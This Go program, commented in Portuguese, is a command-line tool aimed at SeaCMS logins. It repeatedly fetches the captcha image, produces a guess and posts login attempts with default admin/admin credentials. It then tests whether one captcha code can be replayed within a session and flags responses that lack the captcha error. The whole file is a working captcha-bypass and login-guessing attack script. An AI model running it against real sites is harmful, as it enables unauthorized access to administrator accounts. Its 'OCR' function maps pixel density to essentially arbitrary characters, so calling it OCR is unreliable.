package main

import (
	"bytes"
	"crypto/rand"
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"image"
	"image/color"
	_ "image/jpeg"
	"io"
	"net/http"
	"net/http/cookiejar"
	"net/url"
	"os"
	"strings"
	"time"
)

// captcha-ocr-solver — ferramenta de teste AUTORIZADO de captcha/reuso de sessão no SeaCMS.
//
// Objetivo: rodar N tentativas de login com palpite de OCR heurístico e testar
// se a sessão aceita reuso do mesmo código de validação. O OCR não precisa ser
// perfeito: o teste decisivo é estrutural/estatístico.

const captchaErr = "验证码不正确" // "captcha incorreto"

var alphabet = []rune("0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz")

type event struct {
	Try        int      `json:"try,omitempty"`
	Phase      string   `json:"phase"`
	SessionID  string   `json:"phpsessid,omitempty"`
	Guess      string   `json:"guess,omitempty"`
	CaptchaBad *bool    `json:"captcha_bad,omitempty"`
	Status     int      `json:"status,omitempty"`
	SetCookie  []string `json:"set_cookie,omitempty"`
	Body       string   `json:"body,omitempty"`
	Message    string   `json:"message,omitempty"`
	Error      string   `json:"error,omitempty"`
}

var (
	jsonOut bool
	enc     *json.Encoder
)

func emit(e event) {
	if jsonOut {
		enc.Encode(e)
		return
	}
	var b strings.Builder
	if e.Try > 0 {
		fmt.Fprintf(&b, "[try %d] ", e.Try)
	}
	fmt.Fprintf(&b, "%s", e.Phase)
	if e.SessionID != "" {
		fmt.Fprintf(&b, " PHPSESSID=%s", e.SessionID)
	}
	if e.Guess != "" {
		fmt.Fprintf(&b, " guess=%q", e.Guess)
	}
	if e.Status != 0 {
		fmt.Fprintf(&b, " status=%d", e.Status)
	}
	if e.CaptchaBad != nil {
		if *e.CaptchaBad {
			b.WriteString(" captcha=ERRADO")
		} else {
			b.WriteString(" captcha=OK?(sem-erro)")
		}
	}
	if e.Message != "" {
		fmt.Fprintf(&b, " :: %s", e.Message)
	}
	if e.Error != "" {
		fmt.Fprintf(&b, " ERRO=%s", e.Error)
	}
	fmt.Println(b.String())
	for _, c := range e.SetCookie {
		fmt.Printf("    Set-Cookie: %s\n", c)
	}
	if e.Body != "" {
		fmt.Printf("    body: %s\n", e.Body)
	}
}

func randSessionID() string {
	b := make([]byte, 13)
	rand.Read(b)
	return hex.EncodeToString(b) // 26 hex chars, parecido com PHPSESSID
}

// newClient cria um http.Client com cookiejar próprio e PHPSESSID pré-setado.
func newClient(base *url.URL, sid string, timeout time.Duration) (*http.Client, error) {
	jar, err := cookiejar.New(nil)
	if err != nil {
		return nil, err
	}
	jar.SetCookies(base, []*http.Cookie{{Name: "PHPSESSID", Value: sid, Path: "/"}})
	return &http.Client{
		Jar:     jar,
		Timeout: timeout,
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			if len(via) >= 5 {
				return http.ErrUseLastResponse
			}
			return nil
		},
	}, nil
}

// fetchCaptcha baixa o JPEG do captcha usando a sessão do client.
func fetchCaptcha(client *http.Client, base string) ([]byte, []string, error) {
	req, err := http.NewRequest(http.MethodGet, strings.TrimRight(base, "/")+"/include/vdimgck.php", nil)
	if err != nil {
		return nil, nil, err
	}
	req.Header.Set("User-Agent", "captcha-ocr-solver/1.0")
	resp, err := client.Do(req)
	if err != nil {
		return nil, nil, err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	if err != nil {
		return nil, nil, err
	}
	return data, resp.Header["Set-Cookie"], nil
}

// solveOCR decodifica o JPEG, binariza e produz um palpite de 4 chars por heurística.
func solveOCR(jpeg []byte) (string, error) {
	img, _, err := image.Decode(bytes.NewReader(jpeg))
	if err != nil {
		return "", err
	}
	b := img.Bounds()
	w, h := b.Dx(), b.Dy()
	if w <= 0 || h <= 0 {
		return "", fmt.Errorf("imagem vazia")
	}

	// binariza: pixel escuro = tinta do glyph
	dark := make([]bool, w*h)
	for y := 0; y < h; y++ {
		for x := 0; x < w; x++ {
			r, g, bl, _ := img.At(b.Min.X+x, b.Min.Y+y).RGBA()
			gray := (299*uint32(r>>8) + 587*uint32(g>>8) + 114*uint32(bl>>8)) / 1000
			if gray < 128 {
				dark[y*w+x] = true
			}
		}
	}
	_ = color.Gray{} // escala de cinza usada acima

	// 4 colunas iguais
	var guess strings.Builder
	colW := w / 4
	if colW < 1 {
		colW = 1
	}
	for i := 0; i < 4; i++ {
		x0 := i * colW
		x1 := x0 + colW
		if i == 3 {
			x1 = w
		}
		darkCount, total := 0, 0
		// histogramas simples por coluna/linha (base para heurística)
		topHalf, bottomHalf := 0, 0
		leftHalf, rightHalf := 0, 0
		midX := (x0 + x1) / 2
		midY := h / 2
		for y := 0; y < h; y++ {
			for x := x0; x < x1; x++ {
				total++
				if dark[y*w+x] {
					darkCount++
					if y < midY {
						topHalf++
					} else {
						bottomHalf++
					}
					if x < midX {
						leftHalf++
					} else {
						rightHalf++
					}
				}
			}
		}
		guess.WriteRune(pickGlyph(darkCount, total, topHalf, bottomHalf, leftHalf, rightHalf))
	}
	return guess.String(), nil
}

// pickGlyph mapeia estatísticas de densidade para um caractere do alfabeto.
// Heurística intencionalmente simples: não busca precisão, só um palpite estável.
func pickGlyph(dark, total, top, bottom, left, right int) rune {
	if total == 0 {
		return '0'
	}
	// índice composto por densidade + assimetrias verticais/horizontais
	density := dark * 997 / total
	vbias := 0
	if dark > 0 {
		vbias = (top - bottom + dark) * 13 / (dark + 1)
	}
	hbias := 0
	if dark > 0 {
		hbias = (left - right + dark) * 7 / (dark + 1)
	}
	idx := (density + vbias + hbias) % len(alphabet)
	if idx < 0 {
		idx += len(alphabet)
	}
	return alphabet[idx]
}

// postLogin envia o POST de login usando a sessão do client.
func postLogin(client *http.Client, base, userid, pwd, validate string) (status int, body string, setCookie []string, bad bool, err error) {
	form := url.Values{}
	form.Set("dopost", "login")
	form.Set("userid", userid)
	form.Set("pwd", pwd)
	form.Set("validate", validate)

	req, err := http.NewRequest(http.MethodPost, strings.TrimRight(base, "/")+"/login.php", strings.NewReader(form.Encode()))
	if err != nil {
		return 0, "", nil, false, err
	}
	req.Header.Set("Content-Type", "application/x-www-form-urlencoded")
	req.Header.Set("User-Agent", "captcha-ocr-solver/1.0")
	resp, err := client.Do(req)
	if err != nil {
		return 0, "", nil, false, err
	}
	defer resp.Body.Close()
	raw, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	full := string(raw)
	bad = strings.Contains(full, captchaErr)
	return resp.StatusCode, full, resp.Header["Set-Cookie"], bad, nil
}

func clip(s string, n int) string {
	if len(s) <= n {
		return s
	}
	return s[:n]
}

func main() {
	var (
		baseURL    string
		userid     string
		pwd        string
		tries      int
		timeoutSec int
	)
	flag.StringVar(&baseURL, "url", "", "URL base do alvo SeaCMS (ex: http://ALVO) [obrigatório]")
	flag.StringVar(&userid, "user", "admin", "usuário tentado no login")
	flag.StringVar(&pwd, "pass", "admin", "senha tentada no login")
	flag.IntVar(&tries, "tries", 30, "número de tentativas de GET-captcha + POST-login")
	flag.IntVar(&timeoutSec, "timeout", 15, "timeout HTTP por requisição, em segundos")
	flag.BoolVar(&jsonOut, "json", false, "emitir NDJSON (um objeto JSON por linha) em vez de texto")

	flag.Usage = func() {
		fmt.Fprintf(os.Stderr, `captcha-ocr-solver — teste AUTORIZADO de captcha/reuso de sessão (SeaCMS)

Faz, para cada tentativa, numa MESMA sessão (cookiejar por tentativa):
  GET /include/vdimgck.php  -> decodifica JPEG -> OCR heurístico (palpite 4 chars)
  POST /login.php           -> dopost=login&userid=<user>&pwd=<pass>&validate=<palpite>
Depois testa REUSO: 3 POSTs com o MESMO código, sem novo GET de imagem.

Uso:
  captcha-ocr-solver -url http://ALVO -tries 30 [-user admin] [-pass admin] [-json] [-timeout 15]

Exemplo:
  captcha-ocr-solver -url http://ALVO -tries 30 -json

Flags:
`)
		flag.PrintDefaults()
	}
	flag.Parse()

	if baseURL == "" {
		fmt.Fprintln(os.Stderr, "erro: -url é obrigatório")
		flag.Usage()
		os.Exit(2)
	}
	if tries < 1 {
		fmt.Fprintln(os.Stderr, "erro: -tries deve ser >= 1")
		os.Exit(2)
	}
	parsed, err := url.Parse(baseURL)
	if err != nil || parsed.Host == "" {
		fmt.Fprintf(os.Stderr, "erro: -url inválida: %v\n", err)
		os.Exit(2)
	}

	enc = json.NewEncoder(os.Stdout)
	timeout := time.Duration(timeoutSec) * time.Second
	possibleSuccess := false

	emit(event{Phase: "start", Message: fmt.Sprintf("alvo=%s tries=%d", baseURL, tries)})

	for t := 1; t <= tries; t++ {
		sid := randSessionID()
		client, err := newClient(parsed, sid, timeout)
		if err != nil {
			emit(event{Try: t, Phase: "client", Error: err.Error()})
			continue
		}

		jpeg, sc1, err := fetchCaptcha(client, baseURL)
		if err != nil {
			emit(event{Try: t, Phase: "get-captcha", SessionID: sid, SetCookie: sc1, Error: err.Error()})
			continue
		}
		emit(event{Try: t, Phase: "get-captcha", SessionID: sid, SetCookie: sc1, Message: fmt.Sprintf("%d bytes", len(jpeg))})

		guess, err := solveOCR(jpeg)
		if err != nil {
			emit(event{Try: t, Phase: "ocr", SessionID: sid, Error: err.Error()})
			continue
		}
		emit(event{Try: t, Phase: "ocr", SessionID: sid, Guess: guess})

		status, body, sc2, bad, err := postLogin(client, baseURL, userid, pwd, guess)
		if err != nil {
			emit(event{Try: t, Phase: "post-login", SessionID: sid, Guess: guess, Error: err.Error()})
			continue
		}
		badp := bad
		emit(event{Try: t, Phase: "post-login", SessionID: sid, Guess: guess, Status: status, CaptchaBad: &badp, SetCookie: sc2, Body: clip(body, 500)})
		if !bad {
			possibleSuccess = true
			emit(event{Try: t, Phase: "POSSIVEL_SUCESSO", SessionID: sid, Guess: guess, Status: status, SetCookie: sc2, Body: body, Message: "resposta NAO contem a string de erro do captcha"})
		}
	}

	// ---- Teste de REUSO: 1 OCR, mesmo PHPSESSID e código, 3 POSTs sem novo GET ----
	emit(event{Phase: "reuse-test", Message: "resolver 1x e reenviar o MESMO codigo 3 vezes na mesma sessao"})
	sid := randSessionID()
	client, err := newClient(parsed, sid, timeout)
	if err != nil {
		emit(event{Phase: "reuse-client", Error: err.Error()})
	} else {
		jpeg, sc, err := fetchCaptcha(client, baseURL)
		if err != nil {
			emit(event{Phase: "reuse-get", SessionID: sid, SetCookie: sc, Error: err.Error()})
		} else {
			guess, err := solveOCR(jpeg)
			if err != nil {
				emit(event{Phase: "reuse-ocr", SessionID: sid, Error: err.Error()})
			} else {
				emit(event{Phase: "reuse-ocr", SessionID: sid, Guess: guess, Message: "codigo fixado para reuso"})
				for r := 1; r <= 3; r++ {
					status, body, sc2, bad, err := postLogin(client, baseURL, userid, pwd, guess)
					if err != nil {
						emit(event{Try: r, Phase: "reuse-post", SessionID: sid, Guess: guess, Error: err.Error()})
						continue
					}
					badp := bad
					emit(event{Try: r, Phase: "reuse-post", SessionID: sid, Guess: guess, Status: status, CaptchaBad: &badp, SetCookie: sc2, Body: clip(body, 500)})
					if !bad {
						possibleSuccess = true
						emit(event{Try: r, Phase: "POSSIVEL_SUCESSO", SessionID: sid, Guess: guess, Status: status, SetCookie: sc2, Body: body, Message: "reuso: resposta NAO contem erro de captcha"})
					}
				}
			}
		}
	}

	if possibleSuccess {
		emit(event{Phase: "done", Message: "POSSIVEL SUCESSO detectado em pelo menos uma resposta"})
	} else {
		emit(event{Phase: "done", Message: "todas as respostas continham o erro de captcha"})
	}
}
